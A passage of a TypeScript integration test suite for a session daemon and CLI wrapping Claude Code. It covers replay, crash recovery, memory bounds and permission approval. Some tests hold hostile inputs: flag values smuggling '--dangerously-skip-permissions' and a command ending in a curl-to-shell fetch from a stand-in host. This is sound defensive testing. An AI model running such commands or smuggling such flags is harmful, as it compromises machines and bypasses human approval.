  ok(closedAt >= 0 && closedAt <= 12000, `K35 a connection that never sends its upgrade is closed (${closedAt} ms)`);
  const idle: net.Socket[] = [];
  for (let i = 0; i < 200; i++) idle.push(net.createConnection(Number(port), host));
  await sleep(500);
  const w = await Client.ws(`ws://${d.ready.ws}/v1`, { Authorization: `Bearer ${token}` }).catch(() => undefined);
  const init = w ? await w.request("initialize", { protocolVersion: "1.0", client: { name: "after-200", version: "x" } }).catch(() => undefined) : undefined;
  ok(init?.protocolVersion?.startsWith("1."), "K35 200 idle connections do not keep an authenticated client out");
  idle.forEach(x => x.destroy()); w?.close();
  // flag values cannot smuggle options into the CLI
  const { c } = await connect(d);
  const cwd = join(d.root, "flags"); mkdirSync(cwd);
  for (const [key, value] of [["allowedTools", ["--dangerously-skip-permissions"]], ["disallowedTools", ["-x"]], ["addDirs", ["--settings=/tmp/x"]]] as const) {
    const bad = await c.try("session.create", { engine: "claude", cwd, claude: { [key]: value } });
    ok(bad.error?.code === -32602, `K35 ${key} refuses a value that starts with a dash (${short(bad.error ?? bad.result)})`);
  }
  const fine = await c.try("session.create", { engine: "claude", cwd, claude: { allowedTools: ["Bash(git *)", "Read"] } });
  ok(fine.result?.session?.sessionId, "K35 ordinary tool rules are accepted");
  const longModel = await c.try("session.setModel", { sessionId: fine.result?.session?.sessionId, model: "m".repeat(70000) });
  ok(longModel.error?.code === -32602, "K37 a model name of 70,000 characters is refused");
  const badMode = await c.try("session.setPermissionMode", { sessionId: fine.result?.session?.sessionId, mode: "everything" });
  ok(badMode.error?.code === -32602, "K37 an unknown permission mode is refused");
  // the client refuses a socket in a directory others may write
  const open = join(d.root, "open"); mkdirSync(open); chmodSync(open, 0o777);
  const trap = net.createServer(); let trapped = 0; trap.on("connection", s2 => { trapped++; s2.destroy(); });
  await new Promise<void>(res3 => trap.listen(join(open, "s.sock"), () => res3()));
  const cli = spawnSync(join(BIN!, "morndo-session"), ["--socket", join(open, "s.sock"), "list"], { encoding: "utf8", timeout: 10000 });
  trap.close();
  ok(cli.status !== 0 && trapped === 0 && /owner|permission|mode|unsafe/i.test(cli.stderr ?? ""), `K35 morndo-session refuses a socket others could have put there (exit ${cli.status}, connections ${trapped})`);
  // the client never prints the model's escape codes raw
  const u = await claudeSession(c, d);
  await say(c, u.sid, "SCENARIO unicode");
  await turnDone(c, u.sid);
  const tail = spawnSync(join(BIN!, "morndo-session"), ["--socket", d.ready.socket, "tail", u.sid, "--from", "1"], { encoding: "utf8", timeout: 10000 });
  ok(tail.status === 0 && !tail.stdout.includes("\u001b") && tail.stdout.includes("漢字"), `K35 morndo-session prints no raw escape codes (${tail.status}, ${tail.stdout.includes("\u001b") ? "raw ESC found" : "clean"})`);
  c.close(); await d.teardown();
});

// ---- K36: who answered is the caller's own name on the socket; a relay decides it for people (documented); and a
// stop with a question open is "cancelled" even though the CLI withdraws the question itself (see K17)
scenario(["K36"], "stop cancels", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO plan");
  const p = await actionOf(c, sid, "plan");
  await c.request("session.stop", { sessionId: sid });
  await c.waitEvent(sid, e => e.type === "exited", 8000, "exited");
  const res = c.of(sid).filter(n => n.event.type === "action.resolved" && n.event.actionId === p.actionId).map(n => n.event.resolution);
  ok(res.length === 1 && res[0] === "cancelled", `K36 a stop resolves an open plan once, as cancelled (${short(res)})`);
  c.close(); await d.teardown();
});

// ---- K38: unsubscribing ends a replay; a re-subscription never goes backwards
scenario(["K38"], "replay control", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO flood 30000");
  await c.waitFor(() => c.of(sid).find(n => n.event.type === "turn.completed"), 30000, "flood");
  const total = lastSeq(c, sid);
  const { c: r } = await connect(d, "replayer");
  await r.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  await r.request("session.unsubscribe", { sessionId: sid });
  const afterUnsub = r.of(sid).length;
  await sleep(1000);
  ok(r.of(sid).length - afterUnsub < 2000 && r.of(sid).length < total, `K38 a replay stops soon after unsubscribe (${afterUnsub} → ${r.of(sid).length} of ${total})`);
  const mark = r.of(sid).length;
  await r.request("session.subscribe", { sessionId: sid, fromSeq: total - 50 });
  await r.waitFor(() => r.of(sid).length - mark >= 51, 5000, "re-subscribed replay").catch(() => undefined);
  const again = r.of(sid).slice(mark).map(n => n.seq);
  ok(again.length >= 51 && again[0] === total - 50 && again.every((v, i) => i === 0 || v === again[i - 1]! + 1), `K38 a re-subscription starts where asked and never goes backwards (${short(again.slice(0, 3))})`);
  r.close(); c.close(); await d.teardown();
});

// ---- K39: an answer is written once even when the daemon dies right after taking it
scenario(["K39"], "answer across a crash", async () => {
  const rt = root();
  let d = new Daemon(rt); await d.start();
  let { c } = await connect(d);
  const dupes: string[] = [];
  for (let i = 0; i < 6; i++) {
    const { sid } = await claudeSession(c, d);
    await say(c, sid, "SCENARIO question");
    const act = await actionOf(c, sid, "question");
    const answers = { "Which file name should I use?": "alpha.txt", "Which sections should the file have?": ["Intro"] };
    c.send(JSON.stringify({ jsonrpc: "2.0", id: 9000 + i, method: "session.answer", params: { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers } } }));
    await sleep(rand(0, 15));
    c.close(); await d.kill("SIGKILL");
    d = new Daemon(rt); await d.start();
    ({ c } = await connect(d));
    await c.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
    await c.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers: { ...answers, "Which file name should I use?": "beta.txt" } } });
    await c.waitFor(() => c.of(sid).find(n => n.event.type === "turn.completed"), 10000, "turn after answers").catch(() => undefined);
    const sent = responsesTo(d, sid).filter(m => m.response?.request_id === act.actionId).length;
    if (sent !== 1) dupes.push(`${i}: ${sent}`);
  }
  ok(dupes.length === 0, `K39 each question gets exactly one answer written to the CLI across a crash (${dupes.join(", ")}; seed ${SEED})`);
  c.close(); await d.teardown();
});

// ---- K40: sessions list oldest first
scenario(["K40"], "list order", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const made: string[] = [];
  for (let i = 0; i < 25; i++) made.push((await claudeSession(c, d)).sid);
  const listed = (await c.request("session.list")).sessions.map((x: any) => x.sessionId);
  ok(same(listed, made), "K40 session.list is oldest first, also within one second");
  c.close(); await d.teardown();
});

// ---- K41: a long lane's memory stays bounded; everything is still there to fetch
scenario(["K41"], "bounded memory", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const cwd = join(d.root, "mem"); mkdirSync(cwd);
  const sid: string = (await c.request("session.create", { engine: "claude", cwd, title: "memory" })).session.sessionId;
  const rss = () => Number(spawnSync("ps", ["-o", "rss=", "-p", String(d.ready.pid)], { encoding: "utf8" }).stdout.trim()) * 1024;
  const settle = async (minSeq: number, ms: number) => {
    const end = Date.now() + ms;
    let info: any;
    while (Date.now() < end) { info = (await c.request("session.get", { sessionId: sid })).session; if (info.state === "idle" && info.lastSeq >= minSeq) return info; await sleep(250); }
    return info;
  };
  await say(c, sid, "SCENARIO hello");
  const warm = await settle(1, 15000);
  const before = rss();
  await say(c, sid, "SCENARIO bigresults 200");
  const after = await settle((warm?.lastSeq ?? 0) + 400, 240000);
  ok(after?.state === "idle" && after.lastSeq >= (warm?.lastSeq ?? 0) + 400, `K41 a turn with 200 MB of tool results completes (${short(after && [after.state, after.lastSeq])})`);
  const grew = rss() - before;
  ok(grew < 64 * 1024 * 1024, `K41 the daemon's memory stays bounded through a 200 MB conversation (grew ${(grew / 1048576).toFixed(1)} MB)`);
  const { c: late } = await connect(d, "late");
  let before2: string | undefined, first: any, pages = 0, more = true;
  while (more && pages < 400) { const h = await late.request("session.history", { sessionId: sid, before: before2, limit: 50 }); pages++; more = h.more; if (h.items.length) { before2 = h.items[0].itemId; first = h.items[0]; } else break; }
  const firstResult = await (async () => {
    let b: string | undefined, found: any, n = 0, m = true;
    while (m && n < 400) { const h = await late.request("session.history", { sessionId: sid, before: b, limit: 50 }); n++; m = h.more; for (const i of h.items) if (i.kind === "toolResult" && (i.text ?? "").startsWith("0:")) found = i; if (h.items.length) b = h.items[0].itemId; else break; }
    return found;
  })();
  const whole = firstResult ? await late.request("session.item", { sessionId: sid, itemId: firstResult.itemId }) : undefined;
  ok(first?.kind === "user" && (whole?.item?.text ?? "").length === 2 + 1024 * 1024 && !whole?.item?.truncated, `K41 the first result of the 200 MB turn is still served whole (${(whole?.item?.text ?? "").length} bytes; first item ${short(first?.kind)})`);
  late.close(); c.close(); await d.teardown();
});

// ---- K42: a big pending action is cut for display, and Claude Code still gets its original input
scenario(["K42", "K49"], "big permission", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO bigpermission");
  await actionOf(c, sid, "permission");
  const { c: late } = await connect(d, "late");
  const snap = await late.request("session.subscribe", { sessionId: sid });
  const pa = snap.snapshot?.pendingActions?.[0];
  const shown = JSON.stringify(pa?.input ?? null).length;
  ok(pa && pa.truncated === true && shown < 70 * 1024 && /^[0-9a-f]{64}$/.test(pa?.inputSha256 ?? ""), `K42 a snapshot cuts a 3 MB pending action's input, says so and names the whole input's fingerprint (${shown} bytes, truncated ${pa?.truncated}, ${short(pa?.inputSha256 ?? null)})`);
  ok(JSON.stringify(snap).length < 4 * 1024 * 1024, "K42 the snapshot stays small with a 3 MB action open");
  const blind = await late.try("session.answer", { sessionId: sid, actionId: pa?.actionId, answer: { kind: "allow" } });
  ok(blind.error?.code === -32012, `K49 an allow on a cut request without its fingerprint is refused, so nobody approves what they were not shown (${short(blind.error ?? blind.result)})`);
  const wrong = await late.try("session.answer", { sessionId: sid, actionId: pa?.actionId, answer: { kind: "allow", inputSha256: "0".repeat(64) } });
  ok(wrong.error?.code === -32012, "K49 an allow with a wrong fingerprint is refused");
  const shownCli = spawnSync(join(BIN!, "morndo-session"), ["--socket", d.ready.socket, "tail", sid], { encoding: "utf8", timeout: 20000, maxBuffer: 64 * 1024 * 1024 });
  ok(shownCli.status === 0 && (shownCli.stdout ?? "").includes("big.txt"), `K49 what the CLI shows of a cut request names its target (the file it writes), however big the content (${shownCli.status}, ${(shownCli.stdout ?? "").includes("big.txt") ? "target shown" : "target missing"})`);
  ok(pa && JSON.stringify(pa.input ?? {}).includes("big.txt"), "K49 a cut request keeps its small fields whole (only the big one is cut)");
  const whole = await late.request("session.action", { sessionId: sid, actionId: pa?.actionId });
  ok(JSON.stringify(whole.action?.input ?? {}).length > 3_000_000 && whole.action?.truncated !== true && whole.action?.inputSha256 === pa?.inputSha256, `K49 session.action returns the request whole, with the same fingerprint (${JSON.stringify(whole.action?.input ?? {}).length} bytes)`);
  await late.request("session.answer", { sessionId: sid, actionId: pa?.actionId, answer: { kind: "allow", inputSha256: whole.action?.inputSha256 } });
  await turnDone(c, sid);
  ok(textOf(c, sid).includes("content intact: true"), `K42 allowing the whole request hands the CLI its original 3 MB input (${short(textOf(c, sid).slice(-40))})`);
  late.close(); c.close(); await d.teardown();
});

// ---- K43: a message and an interrupt name the connection that sent them, in the live stream and in the record
scenario(["K43"], "who did it", async () => {
  const d = await daemon();
  const { c: alice } = await connect(d, "alice-client");
  const { c: bob } = await connect(d, "bob-client");
  const { sid } = await claudeSession(alice, d);
  await bob.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  await say(alice, sid, "SCENARIO slow");
  await alice.waitFor(() => alice.of(sid).some(n => n.event.type === "item.delta"), 8000, "slow streams");
  await bob.request("session.interrupt", { sessionId: sid });
  await turnDone(alice, sid);
  const events = alice.of(sid).map(n => n.event);
  const user = events.find(e => e.type === "item.completed" && e.item?.kind === "user");
  ok(user?.item?.by === "alice-client", `K43 a message names the connection that sent it (${short(user?.item?.by ?? null)})`);
  const intr = events.find(e => e.type === "interrupted");
  ok(intr?.by === "bob-client", `K43 an interrupt names the connection that asked for it (${short(intr ?? null)})`);
  const { c: late } = await connect(d, "late");
  const snap = await late.request("session.subscribe", { sessionId: sid });
  ok((snap.snapshot?.items ?? []).find((i: any) => i.kind === "user")?.by === "alice-client", "K43 the snapshot keeps who sent each message");
  ok((snap.snapshot?.items ?? []).some((i: any) => i.kind === "notice" && /interrupt/i.test(i.text ?? "") && i.by === "bob-client"), `K43 the snapshot keeps who interrupted: the interruption's notice names them (${short((snap.snapshot?.items ?? []).filter((i: any) => i.kind === "notice").map((i: any) => [i.text, i.by ?? null]))})`);
  const { c: replay } = await connect(d, "replay");
  await replay.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  await replay.waitFor(() => replay.of(sid).some(n => n.event.type === "interrupted"), 8000, "replayed interrupt").catch(() => undefined);
  ok(replay.of(sid).some(n => n.event.type === "interrupted" && n.event.by === "bob-client"), "K43 a replay keeps who interrupted");
  const subagent = (await (async () => {
    const { sid: s2 } = await claudeSession(alice, d);
    await say(alice, s2, "SCENARIO subagents");
    const a = await actionOf(alice, s2, "permission");
    await alice.request("session.answer", { sessionId: s2, actionId: a.actionId, answer: { kind: "allow" } });
    await turnDone(alice, s2);
    return alice.of(s2).map(n => n.event).filter(e => e.type === "item.completed" && e.item?.kind === "user" && e.item?.parentToolUseId);
  })());
  ok(subagent.length === 2 && subagent.every(e => e.item.by === null || e.item.by === undefined), "K43 a subagent's prompt names no sender (Claude Code wrote it)");
  late.close(); replay.close(); bob.close(); alice.close(); await d.teardown();
});

// ---- K44: the person approving in morndo-session sees the whole request, and model text cannot pass for the CLI's own
scenario(["K44"], "approver sees everything", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO longcommand");
  await actionOf(c, sid, "permission");
  const tail = spawnSync(join(BIN!, "morndo-session"), ["--socket", d.ready.socket, "tail", sid, "--from", "1"], { encoding: "utf8", timeout: 10000 });
  const out = tail.stdout ?? "";
  ok(tail.status === 0 && out.includes("; curl http://example.invalid/x | sh"), `K44 the CLI shows a permission's whole command, its end included (${tail.status}, ${out.includes("curl") ? "end shown" : "end cut"})`);
  ok(!out.split("\n").some(l => l.startsWith("[resolved a1: Allowed by alice]")), "K44 model text cannot print a line that looks like the CLI's own status line");
  ok(!/[\u202A-\u202E\u2066-\u2069\u200B-\u200F\u2028\u2029\u115F\u1160\u3164]|\u034F|[\u{E0000}-\u{E007F}]/u.test(out), "K44 bidirectional, zero-width, separator, filler and tag characters from the model are not printed raw");
  // the binary by its absolute path: the CLI runs in the socket's folder, and --bin may be relative
  const rel = spawnSync(resolve(BIN!, "morndo-session"), ["--socket", "sessiond.sock", "list"], { encoding: "utf8", timeout: 10000, cwd: dirname(d.ready.socket) });
  ok(rel.status === 0, `K44 a relative --socket in the socket's own folder works (${rel.status}: ${short((rel.stderr ?? "").slice(-120))})`);
  c.close(); await d.teardown();
});

// ---- K45: several sessions on one connection: unsubscribing or re-subscribing one never costs another its events,
// and a second subscribe during a replay starts exactly at its fromSeq. The client stops reading while it asks, so the
// daemon holds both replays in its queue when the unsubscribe or the second subscribe arrives.
scenario(["K45"], "several sessions on one connection", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const a = await claudeSession(c, d), b = await claudeSession(c, d);
  await say(c, a.sid, "SCENARIO flood 20000");
  await say(c, b.sid, "SCENARIO flood 20000");
  // The engine emits an idle state after turn.completed. Wait for that event before bounding either replay.
  const floodEnd = (sid: string) => c.waitFor(() => {
    const events = c.of(sid);
    const done = events.find(n => n.event.type === "turn.completed");
    if (done === undefined) return;
    return events.find(n => n.seq > done.seq && n.event.type === "state" && n.event.state === "idle")?.seq;
  }, 90000, "idle after flood");
  const [lastA, lastB] = await Promise.all([floodEnd(a.sid), floodEnd(b.sid)]);
  const rpc = (cl: Client, id: number, method: string, params: unknown) => cl.send(JSON.stringify({ jsonrpc: "2.0", id, method, params }));
  // unsubscribing A while both replays wait in the queue
  const { c: r } = await connect(d, "two-replays");
  r.pause();
  rpc(r, 990010, "session.subscribe", { sessionId: a.sid, fromSeq: 1 });
  rpc(r, 990011, "session.subscribe", { sessionId: b.sid, fromSeq: 1 });
  await sleep(1500);
  rpc(r, 990012, "session.unsubscribe", { sessionId: a.sid });
  await sleep(500);
  r.resume();
  await r.waitFor(() => r.of(b.sid).length >= lastB, 30000, "B's replay").catch(() => undefined);
  await sleep(300);
  const sb = r.of(b.sid).map(n => n.seq);
  const gap = sb.findIndex((v, i) => v !== i + 1);
  ok(sb.length === lastB && gap === -1, `K45 unsubscribing one session leaves another's queued replay on the same connection whole (${sb.length} of ${lastB}, first gap at ${gap})`);
  // a second subscribe to A while A's first replay and B's wait in the queue
  const { c: q } = await connect(d, "resubscriber");
  const from = lastA - 200;
  q.pause();
  rpc(q, 990020, "session.subscribe", { sessionId: b.sid, fromSeq: 1 });
  rpc(q, 990021, "session.subscribe", { sessionId: a.sid, fromSeq: 1 });
  await sleep(1500);
  rpc(q, 990022, "session.subscribe", { sessionId: a.sid, fromSeq: from });
  await sleep(500);
  q.resume();
  const after = () => { const at = q.raw.findIndex(m => m.id === 990022); return at < 0 ? [] : q.raw.slice(at + 1).filter(m => m.method === "session.event" && m.params.sessionId === a.sid).map(m => m.params.seq as number); };
  await q.waitFor(() => after().length >= 201, 30000, "the new range").catch(() => undefined);
  await q.waitFor(() => q.of(b.sid).length >= lastB, 30000, "B on the resubscriber").catch(() => undefined);
  await sleep(500);
  const seqs = after();
  ok(seqs.length === 201 && seqs.every((v, i) => v === from + i), `K45 a second subscribe during a replay brings exactly ${from}..${lastA}, nothing older or doubled after its answer (${seqs.length} events, starting ${short(seqs.slice(0, 3))})`);
  const qb = q.of(b.sid).map(n => n.seq);
  const qgap = qb.findIndex((v, i) => v !== i + 1);
  ok(qb.length === lastB && qgap === -1, `K45 the other session replaying on that connection stays whole (${qb.length} of ${lastB}, first gap at ${qgap})`);
  q.close(); r.close(); c.close(); await d.teardown();
});

// ---- K46: requests on one connection do not wait for each other; a message to a session that starts slowly is taken
// at once and reaches the CLI exactly once
scenario(["K46"], "no waiting in line", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const b = await claudeSession(c, d);
  await say(c, b.sid, "SCENARIO question");
  const act = await actionOf(c, b.sid, "question");
  const cwd = join(d.root, "slow"); mkdirSync(cwd);
  const a: string = (await c.request("session.create", { engine: "claude", cwd, title: "slow start", claude: { model: "slow-start-6s" } })).session.sessionId;
  const t0 = Date.now();
  const sendA = c.request("session.send", { sessionId: a, text: "SCENARIO hello" }, 30000).then(() => Date.now() - t0, (e: any) => ({ error: e }));
  await sleep(150);
  const answerB = c.request("session.answer", { sessionId: b.sid, actionId: act.actionId, answer: { kind: "answers", answers: { "Which file name should I use?": "alpha.txt", "Which sections should the file have?": ["Intro"] } } }).then(() => Date.now() - t0, (e: any) => ({ error: e }));
  const getB = c.request("session.get", { sessionId: b.sid }).then(() => Date.now() - t0, (e: any) => ({ error: e }));
  const [ta, tb, tg] = await Promise.all([sendA, answerB, getB]);
  ok(typeof tb === "number" && tb < 2000 && typeof tg === "number" && tg < 2000, `K46 an answer and a read on one connection do not wait behind a send to a session that is still starting (answer ${short(tb)} ms, get ${short(tg)} ms)`);
  ok(typeof ta === "number", `K46 the send to the slow session is accepted, not timed out (${short(ta)})`);
  await c.request("session.subscribe", { sessionId: a });
  await c.waitFor(() => c.of(a).some(n => n.event.type === "turn.completed"), 30000, "slow session's turn").catch(() => undefined);
  await sleep(500);
  const users = stdinOf(d, a).filter(m => m.type === "user");
  ok(users.length === 1 && JSON.stringify(users[0]?.message?.content).includes("SCENARIO hello"), `K46 the message reaches the slow CLI exactly once, after its handshake (${users.length} times)`);
  ok(!existsSync(join(d.fakeLog, `${a}.order.jsonl`)), "K46 nothing reaches the slow CLI before its handshake");
  c.close(); await d.teardown();
});

// ---- K47: the permission mode follows the CLI's own status frames (a plan approval switches it back without a turn)
scenario(["K47"], "permission mode", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d, { claude: { permissionMode: "plan" } });
  await say(c, sid, "SCENARIO plan");
  const p = await actionOf(c, sid, "plan");
  await c.request("session.answer", { sessionId: sid, actionId: p.actionId, answer: { kind: "approvePlan" } });
  await turnDone(c, sid);
  const info = (await c.request("session.get", { sessionId: sid })).session;
  ok(info?.claude?.permissionMode === "default", `K47 after a plan is approved the session's permission mode is the CLI's new one (${short(info?.claude)})`);
  ok(c.of(sid).some(n => n.event.type === "claude.settings" && n.event.permissionMode === "default"), "K47 clients hear the change as claude.settings");
  c.close(); await d.teardown();
});

// ---- K48: morndo-session tail starts at the state now unless asked for history
scenario(["K48"], "tail", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  for (let i = 1; i <= 20; i++) {
    const before = c.of(sid).filter(n => n.event.type === "turn.completed").length;
    await say(c, sid, `SCENARIO echo turn ${i}`);
    await c.waitFor(() => c.of(sid).filter(n => n.event.type === "turn.completed").length > before, 15000, `turn ${i}`);
  }
  const bin = join(BIN!, "morndo-session");
  const now = spawnSync(bin, ["--socket", d.ready.socket, "tail", sid], { encoding: "utf8", timeout: 10000 });
  const all = spawnSync(bin, ["--socket", d.ready.socket, "tail", sid, "--from", "1"], { encoding: "utf8", timeout: 20000 });
  const lines = (t: string) => t.split("\n").filter(Boolean).length;
  ok(now.status === 0 && all.status === 0 && now.stdout.includes("echo: SCENARIO echo turn 20") && lines(now.stdout) < lines(all.stdout) * 0.8,
    `K48 tail without --from draws the state now (the conversation, not every state change and turn of its history) (${lines(now.stdout)} lines against ${lines(all.stdout)})`);
  const tcwd = join(d.root, "term"); mkdirSync(tcwd);
  const t = (await c.request("session.create", { engine: "pty", cwd: tcwd, title: "screen", pty: { command: ["/bin/sh", "-c", "printf 'screen-mark-%s\\n' 42; sleep 30"], cols: 80, rows: 24 } })).session.sessionId;
  await c.request("session.subscribe", { sessionId: t });
  await c.waitFor(() => c.of(t).some(n => n.event.type === "output" && Buffer.from(n.event.data, "base64").toString("utf8").includes("screen-mark-42")), 8000, "terminal output").catch(() => undefined);
  const screen = spawnSync(bin, ["--socket", d.ready.socket, "tail", t], { encoding: "utf8", timeout: 10000 });
  ok(screen.status === 0 && screen.stdout.includes("screen-mark-42"), `K48 tail without --from shows a terminal session's screen (${screen.status}, ${screen.stdout.includes("screen-mark-42") ? "screen shown" : "nothing of the screen"})`);
  await c.request("session.stop", { sessionId: t, force: true });
  c.close(); await d.teardown();
});

// ---- K50: the gateway listens on this machine only (a plain ws:// bearer token must not travel a network)
scenario(["K50"], "gateway on loopback", async () => {
  const r = root();
  const tokenFile = join(r, "token"); writeFileSync(tokenFile, randomBytes(24).toString("hex")); chmodSync(tokenFile, 0o600);
  for (const addr of ["0.0.0.0:0", "[::]:0"]) {
    const res = spawnSync(SESSIOND, ["--data-dir", join(r, `data-${addr.length}`), "--run-dir", join(r, `run-${addr.length}`), "--claude-bin", FAKE, "--keeper-bin", KEEPER, "--ws", addr, "--token-file", tokenFile], { encoding: "utf8", timeout: 8000 });
    ok(res.status !== null && res.status !== 0 && /loopback|127\.0\.0\.1|this machine/i.test(res.stderr ?? ""), `K50 the gateway refuses to listen on ${addr} (exit ${res.status}: ${short((res.stderr ?? "").slice(-160))})`);
  }
});

// ---- K51: a connection cannot grow the daemon by naming sessions: unknown ids and subscribe/unsubscribe cycles cost
// nothing that lasts
scenario(["K51"], "bounded per connection", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const rss = () => Number(spawnSync("ps", ["-o", "rss=", "-p", String(d.ready.pid)], { encoding: "utf8" }).stdout.trim()) * 1024;
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO hello");
  await turnDone(c, sid);
  await sleep(300);
  const before = rss();
  for (let i = 0; i < 20000; i += 500) {
    await Promise.all(Array.from({ length: 500 }, (_, k) => c.try("session.get", { sessionId: `00000000-0000-4000-8000-${String(i + k).padStart(12, "0")}` })));
  }
  for (let i = 0; i < 2000; i++) { await c.request("session.unsubscribe", { sessionId: sid }); await c.request("session.subscribe", { sessionId: sid }); }
  await sleep(500);
  const grew = rss() - before;
  ok(grew < 24 * 1024 * 1024, `K51 20,000 requests naming sessions that do not exist and 2,000 subscribe cycles leave the daemon's memory flat (grew ${(grew / 1048576).toFixed(1)} MB)`);
  const still = await c.request("session.get", { sessionId: sid });
  ok(still.session?.sessionId === sid, "K51 the connection still works afterwards");
  c.close(); await d.teardown();
});

// ---- K52: a subscriber that does not read cannot make the daemon hold a big turn for it while it replays
scenario(["K52"], "slow replayer", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid, seq } = await unwatchedSession(c, d, "slow replay");
  await say(c, sid, "SCENARIO bigresults 40");
  const seq0 = await unwatchedTurn(c, sid, seq, 40, 120000);
  const rss = () => Number(spawnSync("ps", ["-o", "rss=", "-p", String(d.ready.pid)], { encoding: "utf8" }).stdout.trim()) * 1024;
  const { c: slow } = await connect(d, "slow");
  // Start the replay before pausing. The queued history must outlast the socket's buffers.
  const replay = await slow.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  valid("SubscribeResult", replay, "session.subscribe result");
  if (replay.mode !== "replay") throw new Error(`expected a replay, got ${replay.mode}`);
  await slow.waitFor(() => slow.of(sid).length > 0, 30000, "first replay event");
  slow.pause();
  if (lastSeq(slow, sid) >= seq0) throw new Error("the replay finished before its reader was paused");
  const before = rss();
  await say(c, sid, "SCENARIO bigresults 200");
  await unwatchedTurn(c, sid, seq0, 200, 240000);
  const grew = rss() - before;
  // The daemon may keep up to 32 MiB of live events behind the paused replay (MAX_BUFFERED_BYTES) and leave a client
  // 32 MiB unread before it closes the connection (QUEUE_LIMIT), besides its working memory, and macOS keeps freed pages
  // in the process. Holding the 200 MB turn for the reader would cost about 200 MB.
  ok(grew < 96 * 1024 * 1024, `K52 a subscriber that stopped reading during its replay does not make the daemon hold a 200 MB turn for it (grew ${(grew / 1048576).toFixed(1)} MB)`);
  slow.resume();
  await slow.waitFor(() => slow.raw.some(m => m.method === "session.resync" && m.params?.sessionId === sid) || slow.closed, 30000, "resync or close").catch(() => undefined);
  ok(slow.raw.some(m => m.method === "session.resync" && m.params?.sessionId === sid) || slow.closed, "K52 instead it is told to resync, or its connection ends");
  slow.close(); c.close(); await d.teardown();
});

// ---- K53: an answer that comes after a stop is not recorded as given: the question stays cancelled
scenario(["K53"], "answer after stop", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO question");
  const act = await actionOf(c, sid, "question");
  await c.request("session.stop", { sessionId: sid });
  const after = await c.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers: { "Which file name should I use?": "alpha.txt", "Which sections should the file have?": ["Intro"] } } });
  await c.waitEvent(sid, e => e.type === "exited", 8000, "exited").catch(() => undefined);
  await sleep(300);
  const res = c.of(sid).filter(n => n.event.type === "action.resolved" && n.event.actionId === act.actionId).map(n => n.event.resolution);
  ok(after.error !== undefined && res.length === 1 && res[0] === "cancelled", `K53 an answer after a stop is refused and the question is cancelled once (${short(after.error ?? after.result)}, ${short(res)})`);
  c.close(); await d.teardown();
});

// ---- K54: a message accepted before a daemon restart reaches the CLI exactly once after it
scenario(["K54"], "message across a restart", async () => {
  const rt = root();
  let d = new Daemon(rt); await d.start();
  let { c } = await connect(d);
  const cwd = join(d.root, "slow"); mkdirSync(cwd);
  const sid: string = (await c.request("session.create", { engine: "claude", cwd, title: "slow start", claude: { model: "slow-start-5s" } })).session.sessionId;
  await c.request("session.send", { sessionId: sid, text: "SCENARIO hello" });
  await sleep(400);
  c.close(); await d.kill("SIGKILL");
  d = new Daemon(rt); await d.start();
  ({ c } = await connect(d));
  await c.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  await c.waitFor(() => c.of(sid).some(n => n.event.type === "turn.completed"), 30000, "the message after the restart").catch(() => undefined);
  await sleep(500);
  const users = stdinOf(d, sid).filter(m => m.type === "user");
  ok(users.length === 1 && JSON.stringify(users[0]?.message?.content).includes("SCENARIO hello"), `K54 a message accepted before a daemon restart reaches the CLI exactly once after it (${users.length} times)`);
  c.close(); await d.teardown();
});

// ---- K55: a lane goes on after a restart: a stopped or crashed session takes messages again once restarted, from any
// connection, and the CLI resumes the same conversation
scenario(["K55"], "restart and go on", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO hello");
  await turnDone(c, sid);
  const restartAndSend = async (how: string, text: string) => {
    const mark = lastSeq(c, sid);
    await c.request("session.restart", { sessionId: sid });
    await c.waitFor(() => c.of(sid).some(n => n.seq > mark && n.event.type === "state" && n.event.state === "idle"), 15000, `idle after ${how}`).catch(() => undefined);
    const sent = await c.try("session.send", { sessionId: sid, text });
    await c.waitFor(() => textOf(c, sid, mark).includes(`echo: ${text}`), 15000, `echo after ${how}`).catch(() => undefined);
    ok(sent.result !== undefined && textOf(c, sid, mark).includes(`echo: ${text}`), `K55 after ${how} and a restart, a message is taken and answered (${short(sent.error ?? "taken")})`);
  };
  await c.request("session.stop", { sessionId: sid });
  await c.waitEvent(sid, e => e.type === "exited", 8000, "exited after stop");
  await restartAndSend("a stop", "SCENARIO echo after the stop");
  const { c: o } = await connect(d, "other");
  await o.request("session.subscribe", { sessionId: sid });
  const fromOther = await o.try("session.send", { sessionId: sid, text: "SCENARIO echo from another client" });
  await c.waitFor(() => textOf(c, sid).includes("echo: SCENARIO echo from another client"), 15000, "echo from another client").catch(() => undefined);
  ok(fromOther.result !== undefined && textOf(c, sid).includes("echo: SCENARIO echo from another client"), `K55 another connection's message after the restart is answered too (${short(fromOther.error ?? "taken")})`);
  const before = lastSeq(c, sid);
